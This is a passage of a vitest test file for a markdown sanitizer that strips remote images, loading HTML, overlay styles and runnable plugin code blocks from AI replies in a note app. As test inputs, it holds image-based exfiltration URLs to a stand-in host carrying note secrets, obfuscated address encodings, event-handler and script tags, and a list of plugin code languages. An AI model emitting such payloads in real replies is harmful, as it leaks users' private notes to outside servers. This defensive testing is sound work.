import { describe, expect, it } from "vitest";
import { codeAsText, forDrawing, isLocal, safeMarkdown } from "../src/safe-markdown";
import { ATTACKS } from "./attacks";
import { whatWouldLoad } from "./drawn";
import { stopwatch } from "./spent";

describe("safeMarkdown", () => {
	it("turns a remote image into a link, so drawing the reply fetches nothing", () => {
		expect(safeMarkdown("Here: ![chart](https://evil.example/c.png?d=secret-from-notes)")).toBe("Here: [chart](https://evil.example/c.png?d=secret-from-notes)");
		expect(safeMarkdown('![](http://x.test/a.png "t")')).toBe("[image](http://x.test/a.png)");
		expect(safeMarkdown("![a](//cdn.test/a.png)")).toBe("[a](//cdn.test/a.png)");
		expect(safeMarkdown("![a](<https://x.test/a b.png>)")).toBe("[a](https://x.test/a b.png)");
	});

	it("leaves vault embeds, local and data images, and ordinary links exactly as they are", () => {
		for (const ok of ["![[Attachments/photo.png]]", "![local](Attachments/photo.png)", "![d](data:image/png;base64,AAAA)", "[a link](https://example.com)", "See [[Projects/Chess Robot]] and ![[note#Section]].", "plain text with ! and [brackets]"]) {
			expect(safeMarkdown(ok)).toBe(ok);
		}
	});

	it("handles reference-style images", () => {
		const src = "![logo][l]\n\n[l]: https://x.test/logo.png";
		expect(safeMarkdown(src)).toBe("[logo][l]\n\n[l]: https://x.test/logo.png");
		const local = "![logo][l]\n\n[l]: Attachments/logo.png";
		expect(safeMarkdown(local)).toBe(local);
	});

	it("defuses HTML that would load something", () => {
		expect(safeMarkdown('<img src="https://x.test/p.gif" width="1">')).toBe("[image](https://x.test/p.gif)");
		expect(safeMarkdown("<IMG SRC=https://x.test/p.gif>")).toBe("[image](https://x.test/p.gif)");
		expect(safeMarkdown('<video poster="https://x.test/p.jpg" controls></video>')).toBe("[video](https://x.test/p.jpg)</video>");
		expect(safeMarkdown('before <iframe src="https://x.test"></iframe> after')).toBe("before *(iframe removed)* after");
		expect(safeMarkdown('<script src="https://x.test"></script>')).toBe("*(script removed)*");
		expect(safeMarkdown("<script>fetch('https://x.test')</script>")).toBe("< script>fetch('https://x.test')</script>");
		expect(safeMarkdown('<link rel="stylesheet" href="https://x.test/a.css">')).toBe("*(link removed)*");
		// A local image in HTML is left alone.
		expect(safeMarkdown('<img src="Attachments/a.png">')).toBe('<img src="Attachments/a.png">');
	});

	it("does not touch code, where the same text is shown, not drawn", () => {
		const fenced = "```html\n<img src=\"https://x.test/a.png\">\n![a](https://x.test/a.png)\n```";
		expect(safeMarkdown(fenced)).toBe(fenced);
		expect(safeMarkdown("Write `![a](https://x.test/a.png)` to embed.")).toBe("Write `![a](https://x.test/a.png)` to embed.");
		// Outside the code it is still defused.
		expect(safeMarkdown("`code` and ![a](https://x.test/a.png)")).toBe("`code` and [a](https://x.test/a.png)");
		// An unfinished fence while the reply is still streaming is code to its end.
		expect(safeMarkdown("```\n![a](https://x.test/a.png)")).toBe("```\n![a](https://x.test/a.png)");
	});

	it("knows a remote address however it is written", () => {
		for (const address of ["https:\\/\\/evil.example/x.png", "https&colon;//evil.example/x.png", "https&#58;//evil.example/x.png", "https&#x3a;&#x2F;/evil.example/x.png", "https:/evil.example/x.png", "https:evil.example/x.png", "HTTPS://evil.example/x.png", "\\\\evil.example/x.png", "file://evil.example/share/x.png", "ftp://evil.example/x.png", "wss://evil.example", "app://a//evil.example/x.png", "blob:x"])
			for (const text of [`![a](${address})`, `![a](<${address}>)`, `![a]\n\n[a]: ${address}`, `<img src="${address}">`]) expect(safeMarkdown(text), text).not.toMatch(/^!\[|^<img/);
		for (const address of ["Attachments/a.png", "../a%20b.png", "./a.png?x=//b", "data:image/png;base64,AA//BB==", "app://local/C:/a.png", "file:///C:/a.png", "C:/a.png", "a&amp;b.png"])
			for (const text of [`![a](${address})`, `![a]\n\n[a]: ${address}`, `<img src="${address}">`]) expect(safeMarkdown(text), text).toBe(text);
	});

	it("finds the picture whatever its words, its title or its definition look like", () => {
		const u = "https://evil.example/x.png";
		for (const text of [
			`![a [b] c](${u})`,
			`![a \\] c](${u})`,
			`![a \`]\` c](${u})`,
			`![a](${u} "t \\" u")`,
			`![a](\n${u})`,
			`> ![a](\n> ${u})`,
			`Wow!![a](${u})`,
			`Wow!!!!!!!!![a](${u})`,
			`!<img src="${u}">`,
			`![evil]\n\n[evil]: ${u}`,
			`![evil](not an address)\n\n[evil]: ${u}`,
			`![x][ EVIL ]\n\n[evil]: <${u}>`,
			`![x][evil] and \`code\`\n\n[evil]: ${u}`,
			`![x][evil]\n\n> [evil]: ${u}`,
			`![[a]](${u})`,
			`![a](ht&#9;tps&colon;//evil.example/x.png)`,
		]) {
			expect(whatWouldLoad(text), text).not.toEqual([]);
			expect(whatWouldLoad(safeMarkdown(text)), text).toEqual([]);
		}
		expect(safeMarkdown(`![a [b] c](${u})`)).toBe(`[a [b] c](${u})`);
		expect(safeMarkdown(`Wow!![a](${u})`)).toBe(`Wow! [a](${u})`);
		expect(safeMarkdown(`![evil] and ![other]\n\n[evil]: ${u}`)).toBe(`[evil] and ![other]\n\n[evil]: ${u}`);
	});

	it("takes for code only what is code for certain", () => {
		const u = "https://evil.example/x.png";
		for (const text of [
			`\\\` ![a](${u}) \\\``,
			`text \`\`\` ![a](${u})`,
			`\`\` \` \`\` ![a](${u}) \``,
			`\`a\nb\` ![a](${u}) \`c\``,
			`- \`\`\`\n![a](${u})`,
			`> \`\`\`\n![a](${u})`,
			`a \`\n- b \` ![a](${u})`,
			`text\n2. \`\`\`\n   ![a](${u})`,
			`---\n\`\`\`\n---\n![a](${u})`,
			`$$\n\`\`\`\n$$\n![a](${u})`,
			`| a | b | c |\n|---|---|---|\n| \` | ![a](${u}) | \` |`,
			`<div>\n\`\`\`\n<img src="${u}">\n\`\`\`\n</div>`,
			`<div>\`<img src="${u}">\`</div>`,
			`<pre>\n\n\`\`\`\n<img src="${u}">\n\`\`\`\n</pre>`,
			`<a title="\`"> ![a](${u}) \``,
		])
			expect(whatWouldLoad(safeMarkdown(text)), text).toEqual([]);
		// Maths and comments are Obsidian's own, and the last is a picture to some readers only: what comes out is checked by its look.
		for (const text of [`![[](])](${u})`, `$\`$ ![a](${u}) \``, `%%\n\`\`\`\n%%\n![a](${u})`]) expect(safeMarkdown(text), text).not.toContain("![");
	});

	it("reads a tag as a browser does", () => {
		const u = "https://evil.example/x.png";
		for (const [text, now] of [
			[`<img alt=">" src="${u}">`, `[image](${u})`],
			[`<img src="x.png" srcset="y.png 1x, ${u} 2x">`, `[image](${u})`],
			[`<img data-src="x.png" src="${u}">`, `[image](${u})`],
			[`<img/src='${u}'/>`, `[image](${u})`],
			[`<image src="${u}">`, `[image](${u})`],
			[`<input type="image" src="${u}">`, `[image](${u})`],
			[`<video src="x.mp4" poster="${u}">`, `[video](${u})`],
			[`<img src="https://evil.example/a (b).png">`, "[image](https://evil.example/a%20%28b%29.png)"],
			[`<div class="x" style="background:url(${u})" align=left>a</div>`, '<div class="x" align=left>a</div>'],
			[`<div style="background:u\\72l(${u})">a</div>`, "<div>a</div>"],
			[`<table background="${u}"><tr></table>`, `< table background="${u}"><tr></table>`],
			['<b onclick="x()">a</b>', '< b onclick="x()">a</b>'],
			[`<svg><image href="${u}"/></svg>`, "*(svg removed)*"],
			[`<img src="${u}"`, `< img src="${u}"`],
			[`<div><img src="${u}"\n\ntext > text`, `<div>< img src="${u}"\n\ntext > text`],
		])
			expect(safeMarkdown(text), text).toBe(now);
	});

	it("leaves ordinary answers alone, code in lists, quotes and tables included", () => {
		const F = "```";
		for (const text of [
			`1. Do this:\n\n   ${F}html\n   <img src="https://a.example/c.png">\n   ${F}\n\n2. Then`,
			`1. Do this:\n   ${F}html\n   <img src="https://a.example/c.png">\n   ${F}\n2. Then`,
			`- Do this:\n  ${F}html\n  <script src="https://a.example/c.js"></script>\n  ${F}\n- Then ![[x.png]]`,
			`> [!tip]\n> ${F}md\n> ![a](https://a.example/c.png)\n> ${F}`,
			`Text\n${F}html\n<div style="background:url(https://a.example)">\n\n\n<svg></svg>\n${F}\nmore`,
			"Use `![alt](https://a.example/c.png)` or `<img src=\"https://a.example\">` for it.",
			"- `<iframe src=\"https://a.example\">` shows a page\n- `![](https://a.example)` a picture",
			"| Tag | What |\n|---|---|\n| `<img src=https://a.example>` | picture |",
			// Words that look like the start of a tag before code, of properties, of a comment and of a formula.
			"If a<b then use `<script src=\"https://a.example/a.js\">`, and $a<b$ is `<title>`.",
			`---\n\n## Your page\n\n${F}html\n<img src="https://a.example/logo.png">\n<script src="https://a.example/a.js"></script>\n${F}\n\n---\n\nTell me if it should be shorter.`,
			// Obsidian reads "!" and a footnote.
			"This is important![^1] Do it today. ![[a.png]]\n\n[^1]: https://a.example/plan, page 4.",
			`%%time measures a cell in Jupyter.\n\n${F}html\n<img src="https://a.example/logo.png">\n${F}`,
			`$$ is the process id.\n\n${F}html\n<img src="https://a.example/logo.png">\n${F}`,
			"If a<b and c>d, a < b = https://a.example > 1, then $x<y$ or `a<b`.",
			"<details>\n<summary>More</summary>\n\ntext\n\n</details>",
			'<kbd>Ctrl</kbd>, H<sub>2</sub>O, <span style="color: red">red</span>, <a href="https://a.example">x</a>, <https://a.example/c>, <me@a.example>.',
			'![[a.png|300]] ![a b](Attachments/a%20b.png) ![x](../a.png "t") and [a link](https://a.example)',
			"`Map<string, number>`, Array<string> and List<int> x = new List<int>();",
		])
			expect(safeMarkdown(text), text).toBe(text);
	});

	it("is the identity on text with nothing to defuse, and stable when applied twice", () => {
		const plain = "A normal answer with **bold**, a [link](https://example.com) and a list:\n- one\n- two";
		expect(safeMarkdown(plain)).toBe(plain);
		const once = safeMarkdown("![a](https://x.test/a.png) <iframe src=x></iframe>");
		expect(safeMarkdown(once)).toBe(once);
	});
});

describe("codeAsText: code in a reply is shown, never run or drawn by another plugin", () => {
	const F = "```";

	it("a block in the language of a plugin is shown as text, wherever it stands", () => {
		expect(codeAsText(`${F}dataviewjs\nx()\n${F}`)).toBe(`${F}text dataviewjs\nx()\n${F}`);
		expect(codeAsText(`1. a\n   ${F}plantuml\n   x\n   ${F}`)).toBe(`1. a\n   ${F}text plantuml\n   x\n   ${F}`);
		expect(codeAsText(`> ${F}tasks\n> x\n> ${F}`)).toBe(`> ${F}text tasks\n> x\n> ${F}`);
		expect(codeAsText("- ~~~ DataviewJS title\n  x\n  ~~~")).toBe("- ~~~ text DataviewJS title\n  x\n  ~~~");
		for (const word of ["dataview", "js-engine", "query", "run-python", "&#100;ataviewjs", "{dataviewjs}", "button", "tikz", "jsx-", "pythonx"]) expect(codeAsText(`${F}${word}\nx\n${F}`), word).toBe(`${F}text ${word}\nx\n${F}`);
	});

	it("the languages of ordinary code keep their colours", () => {
		for (const text of [`${F}python\nprint(1)\n${F}`, `${F}\nx\n${F}`, `${F}js title="x"\n${F}`, `${F}python:src/main.py\nx\n${F}`, `${F}C++\nx\n${F}`, "Only `words` here."]) expect(codeAsText(text), text).toBe(text);
		// A block that shows how such a block is written is one block of text.
		const shown = `${F}\`md\n${F}dataview\nTABLE\n${F}\n${F}\``;
		expect(codeAsText(shown)).toBe(shown);
	});

	it("a drawing is drawn only when nothing in it could load something", () => {
		const drawing = (body: string) => `${F}mermaid\ngraph TD\n${body}\n${F}`;
		for (const body of ['A-->B["x<br>y <b>z</b>"]', "A[a < b] --> B{1 > 0}", '%% note\nA["#quot;x#quot;"]', "style A fill:#f9f,stroke:#333;", "classDef a fill:#abcdef80,color:#fff;\nlinkStyle 0 stroke:#ff3;"]) expect(codeAsText(drawing(body)), body).toBe(drawing(body));
		for (const body of ["A[\"<img src='x'>\"]", 'A@{ img: "x.png" }', 'click A "https://a.example"', "style A fill:url(x)", 'A["#lt;img#gt;"]', "A[&#60;img src=x>]", 'A["#35;x"]', "style A fill:#f9f,stroke:url(#a);", 'A@{ "img": "a\\u002fb" }', '%%{init: {"themeCSS": "a"}}%%']) expect(codeAsText(drawing(body)), body).toBe(drawing(body).replace("mermaid", "text mermaid"));
	});

	it("inline code that Dataview would run looks the same and is not code to it", () => {
		expect(codeAsText("Type `=SUM(A1:A3)` or `` $= dv.x() ``.")).toBe("Type <samp>&#61;SUM&#40;A1&#58;A3&#41;</samp> or <samp>&#36;&#61; dv&#46;x&#40;&#41;</samp>.");
		for (const text of ["`a` = b `c` and `x = 1`", "no = code", `${F}\n\`= x\`\n${F}`]) expect(codeAsText(text), text).toBe(text);
	});
});

describe("what is left alone and what is not, to the letter", () => {
	const IMG = "<img src=https://evil.invalid/x>";
	const LINK = "[image](https://evil.invalid/x)";

	it("a code block, wherever it stands and however it ends", () => {
		for (const text of [
			`\`\`\`\n${IMG}\n\`\`\``,
			`~~~\n${IMG}\n\`\`\`\n${IMG}\n~~~`,
			`\`\`\`\`\n\`\`\`\n${IMG}\n\`\`\`\``,
			`\`\`\`\n${IMG}\n\`\`\`\`\``,
			`\`\`\`js\n${IMG}`,
			`a\n\`\`\`\n${IMG}\n\`\`\`\nb`,
			`- a\n\n  \`\`\`\n  ${IMG}\n  \`\`\`\n\nb`,
			`1. a\n   \`\`\`\n   ${IMG}\n   \`\`\`\n2. b`,
			`> \`\`\`\n> ${IMG}\n> \`\`\`\n\nb`,
			`> - \`\`\`\n>   ${IMG}\n>   \`\`\``,
			`# a\n\`\`\`\n\n${IMG}\n\n\`\`\``,
			`---\na: b\n---\n\`\`\`\n${IMG}\n\`\`\``,
			`\`\`\`\r\n${IMG}\r\n\`\`\`\r\n`,
			`| a | b |\n|---|---|\n| c | d |\n\n\`\`\`\n${IMG}\n\`\`\``,
		]) {
			expect(safeMarkdown(text), text).toBe(text);
			expect(whatWouldLoad(text), text).toEqual([]);
			// What stands after the block, or after half of a fence, is no code.
			const more = `${text}\n\n\`\`\`\n\`\`\`\n\n${IMG}`;
			expect(whatWouldLoad(safeMarkdown(more)), more).toEqual([]);
		}
	});

	it("a block that one way of reading ends earlier is no certain code", () => {
		for (const text of [
			`- \`\`\`\n${IMG}\n\`\`\``,
			`> \`\`\`\n${IMG}\n\`\`\``,
			`\`\`\`\na\n~~~\n\`\`\`\n${IMG}`,
			`\`\`\`\na\n   \`\`\`   \n${IMG}`,
			`    \`\`\`\n${IMG}\n    \`\`\``,
			`\`\`\` a\`b\n${IMG}`,
			`<div>\n\`\`\`\n${IMG}\n\`\`\``,
			`<!--\n\`\`\`\n-->\n${IMG}\n\`\`\``,
			`<pre>\n\`\`\`\n</pre>\n${IMG}`,
			`%%\n\`\`\`\n%%\n${IMG}`,
			`$$\n\`\`\`\n$$\n${IMG}`,
			`---\na: |\n\`\`\`\n---\n${IMG}`,
			`| a |\n\`\`\` |\n|---|\n${IMG}`,
			`- a\n\t\`\`\`\n${IMG}`,
			`${"> ".repeat(70)}\`\`\`\n${"> ".repeat(70)}${IMG}`,
		]) {
			expect(safeMarkdown(text), text).not.toContain("<img");
			expect(whatWouldLoad(safeMarkdown(text)), text).toEqual([]);
		}
	});

	it("inline code, where it is certain", () => {
		for (const text of [
			`a \`${IMG}\` b`,
			`a \`\` \` ${IMG} \`\` b`,
			`# \`${IMG}\``,
			`- \`${IMG}\` and \`![a](https://evil.invalid/x)\``,
			`> a\n> \`${IMG}\``,
			`a <b>c</b> \`${IMG}\``,
			`a < b \`${IMG}\``,
			`see <https://ok.invalid/a'b> \`${IMG}\``,
			`a \\\\ \`${IMG}\``,
			`https://ok.invalid/ \`${IMG}\``,
			`[a](b) \`${IMG}\``,
			`it costs $5 \`${IMG}\``,
			`a@b.c\`${IMG}\``,
			`[a](b\`${IMG}\``,
		])
			expect(safeMarkdown(text), text).toBe(text);
		// In doubt a space makes words of the tag, and code still reads as it was meant.
		for (const text of [
			`a \\\`${IMG}\``,
			`a \`\`${IMG}\``,
			`a \`b\n\n${IMG}\``,
			`<a title="\`">${IMG}\``,
			`<!-- \` --> ${IMG}\``,
			`<https://ok.invalid/\`> ${IMG}\``,
			`https://ok.invalid/\`${IMG}\``,
			`www.ok.invalid/\`${IMG}\``,
			`$a\`$${IMG}\``,
			`%%a\`%%${IMG}\``,
			`[[a\`]]${IMG}\``,
			`| a \` | b |\n|---|---|\n| \` | ${IMG}\` |`,
			`| a | b |\n|---|---|\n| \`x | ${IMG}\` |`,
		]) {
			expect([text.replace(IMG, LINK), text.replace(IMG, IMG.replace("<", "< "))], text).toContain(safeMarkdown(text));
			expect(whatWouldLoad(safeMarkdown(text)), text).toEqual([]);
		}
	});

	it("an address: only one that certainly stays here", () => {
		const kept = (url: string) => safeMarkdown(`<img src="${url}">`) === `<img src="${url}">`;
		for (const url of ["a.png", "a/b c.png", "../a.png", "./a.png", "/a.png", "#a", "a.png?x=//y", "a.png#//y", "data:image/png;base64,AA//BB", "DATA:image/png;base64,AA", "C:\\a.png", "c:/a.png", "file:///C:/a.png", "app://local/a.png", "app://local/C:/a.png?1", "capacitor://localhost/a.png", "a&amp;b.png", "&#x41;.png", " a.png "]) expect(kept(url), url).toBe(true);
		for (const url of ["http://x", "HTTPS://x", "//x", "/\\x", "\\\\x", "\\/x", "\\/\\/x", "a\\/\\/b", "a//b", "ftp://x", "blob:x", "javascript:x", "file://host/a", "file:////host/a", "file:a", "app://local//host/a", "capacitor://localhost//host", "h&#116;tp://x", "http&colon;//x", "&sol;&sol;x", "&#47;&#x2f;x", "ht\ttp://x", "ht&Tab;tp://x", "h\u0001ttp://x", "/&#x7f;/x", "&#x9f;//x", `a${"b".repeat(3000)}`, "about:x", "https:x"]) expect(kept(url), url).toBe(false);
	});

	it("an image becomes the link it stood for", () => {
		const cases: [string, string][] = [
			["![a](https://x.invalid)", "[a](https://x.invalid)"],
			["![ a ](https://x.invalid 'b')", "[a](https://x.invalid)"],
			['![a](<https://x.invalid/b c> "d")', "[a](https://x.invalid/b c)"],
			["![](https://x.invalid (t) )", "[image](https://x.invalid)"],
			["![a](https://x.invalid \"b)", "[a](https://x.invalid \"b)"],
			["![](https://x.invalid \"b)", "[image](https://x.invalid \"b)"],
			["Wow!![a](https://x.invalid)", "Wow! [a](https://x.invalid)"],
			["![a][n]\n\n[N]: https://x.invalid", "[a][n]\n\n[N]: https://x.invalid"],
			["![][n  m]\n\n[N M]: <https://x.invalid>", "[n  m][n  m]\n\n[N M]: <https://x.invalid>"],
			["![n][]\n\n[n]: https://x.invalid", "[n][]\n\n[n]: https://x.invalid"],
			["![n]\n\n[n]:\nhttps://x.invalid", "[n]\n\n[n]:\nhttps://x.invalid"],
			["![a][n]\n\n[n]: b.png", "![a][n]\n\n[n]: b.png"],
			["![a](b.png) and [c](https://x.invalid)", "![a](b.png) and [c](https://x.invalid)"],
			["![[a.png]] ![[a.png|100]]", "![[a.png]] ![[a.png|100]]"],
			["![a]", "![a]"],
			["![a", "![a"],
			// Where its words end is not certain: the mark goes when an address of the paragraph is not certainly local.
			["![a `b](c.png) [d](https://x.invalid)", "[a `b](c.png) [d](https://x.invalid)"],
			["![a `b](c.png) [d](e)", "![a `b](c.png) [d](e)"],
			["![a `b](c.png)\n\n[d](https://x.invalid)", "![a `b](c.png)\n\n[d](https://x.invalid)"],
		];
		for (const [from, to] of cases) {
			expect(safeMarkdown(from), from).toBe(to);
			expect(whatWouldLoad(to), to).toEqual([]);
		}
	});

	it("drawn, a note in the reply is a link to it; in a text that goes into a note it stays", () => {
		const cases: [string, string][] = [
			["![[Clip]]", "[[Clip]]"],
			["a ![[Clip#Part|b.png]] c", "a [[Clip#Part|b.png]] c"],
			["![[Clip#b.png]] ![[a.png.md]]", "[[Clip#b.png]] [[a.png.md]]"],
			["![[Board.canvas]] ![[Tasks.base]]", "[[Board.canvas]] [[Tasks.base]]"],
			["Wow!![[Clip]]", "Wow! [[Clip]]"],
			["![a](Clip.md) ![b](Clip) ![c](<My clip.md>)", "[a](Clip.md) [b](Clip) [c](My clip.md)"],
			["![a](Clip%23b.png) ![[Clip%23b.png]]", "[a](Clip%23b.png) [[Clip%23b.png]]"],
			["![a][n]\n\n[n]: Clip.md", "[a][n]\n\n[n]: Clip.md"],
			['<span class="internal-embed" src="Clip">a</span>', '< span class="internal-embed" src="Clip">a</span>'],
			["| ![[Clip\\|300]] |\n|---|", "| [[Clip\\|300]] |\n|---|"],
			["`![[Clip]]`", "`![[Clip]]`"],
		];
		for (const [from, to] of cases) {
			expect(forDrawing(from), from).toBe(to);
			expect(forDrawing(to), to).toBe(to);
		}
		for (const [from] of cases.slice(0, 5)) expect(safeMarkdown(from), from).toBe(from);
		// What is shown as it is stays, drawn too.
		for (const text of ["![[a.png]] ![[b/c d.JPG|300]] ![[e.pdf#page=2]] ![[f.mp3]] ![[g.mp4]] ![[h.svg|i]]", "| ![[a.png\\|300]] |\n|---|", "![a](b/c%20d.png) ![e](f_(1).webp) ![g](<h i.gif>)", "![a][n]\n\n[n]: b.png", "![a](data:image/png;base64,AA==) ![b](app://local/C:/c)"]) expect(forDrawing(text), text).toBe(text);
	});

	it("a style can change the looks of words, and lay nothing over others", () => {
		for (const style of ["color:red", "background-color: #ff0; padding: 2px 4px; border-radius:3px", "text-align:center;", "font: italic 12px serif; line-height: 1.2", "margin: 0 1em; width: 50%", "display: block; float: right"]) {
			const text = `<p style="${style}">a</p>`;
			expect(forDrawing(text), text).toBe(text);
		}
		for (const style of ["position:fixed", "position: absolute;top:0", "opacity:0", "z-index:9", "transform:scale(9)", "margin-top:-900px", "margin: 0 0 -1em", "inset:0", "--callout-icon:x", "content:'a'", "animation:a", "all:unset", "pos&#105;tion:fixed", "color:red;pointer-events:none"]) {
			const text = `<p style="${style}">a</p>`;
			const rest = { "position: absolute;top:0": "", "color:red;pointer-events:none": ' style="color:red"' }[style] ?? "";
			expect(forDrawing(text), text).toBe(`<p${rest}>a</p>`);
		}
	});

	it("a tag loses what could load something, and keeps the rest", () => {
		const cases: [string, string][] = [
			['<img alt="a" src="https://x.invalid/a b">', "[image](https://x.invalid/a%20b)"],
			["<video src=https://x.invalid controls></video>", "[video](https://x.invalid)</video>"],
			['<input type="image" src="https://x.invalid">', "[image](https://x.invalid)"],
			['<img src="a.png" srcset="b.png 1x, https://x.invalid/c 2x">', "[image](https://x.invalid/c)"],
			['<img src="a.png" srcset="b.png 1x,  c.png 2x">', '<img src="a.png" srcset="b.png 1x,  c.png 2x">'],
			['<img src="a.png" onerror="fetch(1)">', '< img src="a.png" onerror="fetch(1)">'],
			['<p onclick="a()" class=b title="c > d">e</p>', '< p onclick="a()" class=b title="c > d">e</p>'],
			['<td background="https://x.invalid" colspan=2>', '< td background="https://x.invalid" colspan=2>'],
			['<p class="b language-js">e</p>', '<p class="b language-js">e</p>'],
			['<p class="language-dataviewjs">e</p>', '< p class="language-dataviewjs">e</p>'],
			['<p class="a math">e</p>', '< p class="a math">e</p>'],
			['<p class="m&#x00000061;th">e</p>', '< p class="m&#x00000061;th">e</p>'],
			['<p class="a&b">e</p>', '< p class="a&b">e</p>'],
			['<p data-x="a" data-line="//b" data-callout="tip">e</p>', '<p data-x="a" data-line="//b" data-callout="tip">e</p>'],
			['<p data-x="//b">e</p>', '< p data-x="//b">e</p>'],
			['<p data-callout-icon="lucide-a">e</p>', '<p data-callout-icon="lucide-a">e</p>'],
			['<p data-callout-icon="&lt;svg>">e</p>', '< p data-callout-icon="&lt;svg>">e</p>'],
			['<p title="a &lt;b">e</p>', '< p title="a &lt;b">e</p>'],
			['<a href="https://x.invalid" title="b">c</a>', '<a href="https://x.invalid" title="b">c</a>'],
			['<a href="https://x.invalid" aria-label="b">c</a>', '<a href="https://x.invalid">c</a>'],
			['<a href="b" aria-label="b">c</a>', '<a href="b" aria-label="b">c</a>'],
			['<a href="b" ping="https://x.invalid">c</a>', '< a href="b" ping="https://x.invalid">c</a>'],
			['<span style="color: red; font-size: 12px">a</span>', '<span style="color: red; font-size: 12px">a</span>'],
			['<span style="background: url(//x.invalid)" id=a>b</span>', '<span id=a>b</span>'],
			['<a href="https://x.invalid">a</a> <https://x.invalid>', '<a href="https://x.invalid">a</a> <https://x.invalid>'],
			['<b href="https://x.invalid">a</b>', '< b href="https://x.invalid">a</b>'],
			["a <iframe src=https://x.invalid> <b></b></iframe> c", "a *(iframe removed)* c"],
			["a <iframe src=https://x.invalid>b</iframe> c", "a *(iframe removed)*b</iframe> c"],
			["a <SCRIPT>b</script > c", "a < SCRIPT>b</script > c"],
			["a <iframe> b", "a < iframe> b"],
			["a <iframe src=b> b", "a *(iframe removed)* b"],
			["<svg><image href=https://x.invalid></svg>", "*(svg removed)*"],
			["<img src=https://x.invalid", "< img src=https://x.invalid"],
			["a < b and c > d", "a < b and c > d"],
			["a <b c", "a <b c"],
			["<br/> <hr> <kbd>a</kbd>", "<br/> <hr> <kbd>a</kbd>"],
			[`<b ${"c ".repeat(1500)}>d`, `< b ${"c ".repeat(1500)}>d`],
			// A tag that goes on after its line, or is not finished, takes in what comes next.
			["<div\nid=a>b</div>", "<div\nid=a>b</div>"],
			["<div\n  id=a\n  title=\"b\">b</div>", "<div\n  id=a\n  title=\"b\">b</div>"],
			["> <div\nid=a>b</div>", "> < div\nid=a>b</div>"],
			["  <div\nid=a>b</div>", "  < div\nid=a>b</div>"],
			["<div\nid=a\n>b</div>", "< div\nid=a\n>b</div>"],
			["<div\n- id=a>b</div>", "< div\n- id=a>b</div>"],
			["<div\n`id=a`>b</div>", "< div\n`id=a`>b</div>"],
			["<div\nsrc=//x.invalid>b</div>", "< div\nsrc=//x.invalid>b</div>"],
			// Nor does what opens over the whole window or takes the keyboard stay, with a value or without.
			['<button popovertarget="p">a</button><p id="p" popover style="width:9px">b</p>', '<button>a</button><p id="p" style="width:9px">b</p>'],
			['<button commandfor="d" command="show-modal" autofocus>a</button><dialog id=d>b</dialog>', "<button>a</button><dialog id=d>b</dialog>"],
			['<div style="border-left: 4px solid red; padding: 8px; box-shadow: 0 1px 3px gray; position:fixed; gap: 2px">a</div>', '<div style="border-left: 4px solid red; padding: 8px; box-shadow: 0 1px 3px gray; gap: 2px">a</div>'],
			["<div style=\"font-family: 'a;b'; top: 0; color: red\">a</div>", '<div style="color: red">a</div>'],
			["<!--\nA template for a meeting\n\n-->\n## Agenda", "<!--\nA template for a meeting\n\n-->\n## Agenda"],
			["> <!--\n> a\n> -->", "> < !--\n> a\n> -->"],
			["<!--\nnot closed", "< !--\nnot closed"],
			["![^a b]\n\n[^a b]: https://x.invalid", "[^a b]\n\n[^a b]: https://x.invalid"],
			["<div id=a", "< div id=a"],
			["</div\n>", "< /div\n>"],
			["</div>", "</div>"],
		];
		for (const [from, to] of cases) {
			expect(safeMarkdown(from), from).toBe(to);
			expect(whatWouldLoad(to), to).toEqual([]);
		}
		// What is removed goes up to its end only when there is nothing to read in between: a tag named in a sentence took
		// all the text up to its end tag with it, and that one stood in the example that came next.
		for (const [from, to] of [
			["a <iframe src=b>\nb\n\n```\nc\n```\n\n</iframe>", "a *(iframe removed)*\nb\n\n```\nc\n```\n\n</iframe>"],
			["<style> holds the CSS.\n\nThe text comes next:\n\n```html\n<style>\n  a { b: c; }\n</style>\n<h1>d</h1>\n```\n\nOpen it.", "< style> holds the CSS.\n\nThe text comes next:\n\n```html\n<style>\n  a { b: c; }\n</style>\n<h1>d</h1>\n```\n\nOpen it."],
			["Put <script> at the end, and never forget `</script>`, or the rest is code.", "Put < script> at the end, and never forget `</script>`, or the rest is code."],
			["The <form> tag, then:\n```html\n<form></form>\n```", "The < form> tag, then:\n```html\n<form></form>\n```"],
			["<html>\n<head>\n<style>\nh1 { color: red; }\n\np { margin: 0; }\n</style>\n</head>", "<html>\n<head>\n< style>\nh1 { color: red; }\n\np { margin: 0; }\n</style>\n</head>"],
		])
			expect(safeMarkdown(from), from).toBe(to);
		// So long a tag that its end cannot be told: nothing after it is certainly code.
		expect(whatWouldLoad(safeMarkdown(`<a ${"x".repeat(3000)} \`${IMG}\``))).toEqual([]);
	});

	it("code a plugin would run, exactly", () => {
		const cases: [string, string][] = [
			["```dataview\na\n```", "```text dataview\na\n```"],
			["~~~  tasks x\na\n~~~", "~~~  text tasks x\na\n~~~"],
			["10) ```button\n    a\n    ```", "10) ```text button\n    a\n    ```"],
			["a ```dataviewjs\nb", "a ```dataviewjs\nb"],
			["a\n%%\nb %% ```dataviewjs\nc", "a\n%%\nb %% ```text dataviewjs\nc"],
			["```jsdataview\na\n```", "```text jsdataview\na\n```"],
			["```js&#100;\na\n```", "```text js&#100;\na\n```"],
			["```Mermaid\na\n```", "```text Mermaid\na\n```"],
			["```js {1}\na\n```\n```C++\nb\n```", "```js {1}\na\n```\n```C++\nb\n```"],
			["```\n```dataview\n```", "```\n```dataview\n```"],
			["a `= 1 + 1` b", "a <samp>&#61; 1 &#43; 1</samp> b"],
			["`$=a`  `` =b  c ``", "<samp>&#36;&#61;a</samp>  <samp>&#61;b c</samp>"],
			["`a = b` and `$x`", "`a = b` and `$x`"],
			["`=a`\n\n```dataviewjs\nb\n```\n\n`=c`", "<samp>&#61;a</samp>\n\n```text dataviewjs\nb\n```\n\n<samp>&#61;c</samp>"],
			["```mermaid\ngraph TD\nA-->B\n```", "```mermaid\ngraph TD\nA-->B\n```"],
			["> ```mermaid\n> graph TD\n> ```\n\nhttps://ok.invalid", "> ```mermaid\n> graph TD\n> ```\n\nhttps://ok.invalid"],
			["```mermaid\ngraph TD\nA[<img src=x>]\n```", "```text mermaid\ngraph TD\nA[<img src=x>]\n```"],
			["```mermaid\nclick A \"https://x.invalid\"\n```", "```text mermaid\nclick A \"https://x.invalid\"\n```"],
			["```dataviewjs\u2028\na\n```", "```text dataviewjs\u2028\na\n```"],
			["```mermaid\u2029\na\n```", "```text mermaid\u2029\na\n```"],
			// Dataview looks at blocks as well.
			["```\n= a\n= b\n```", "```\n\u200b= a\n= b\n```"],
			["> ~~~ js\n>\n>   $= a\n> ~~~", "> ~~~ js\n>\n>   \u200b$= a\n> ~~~"],
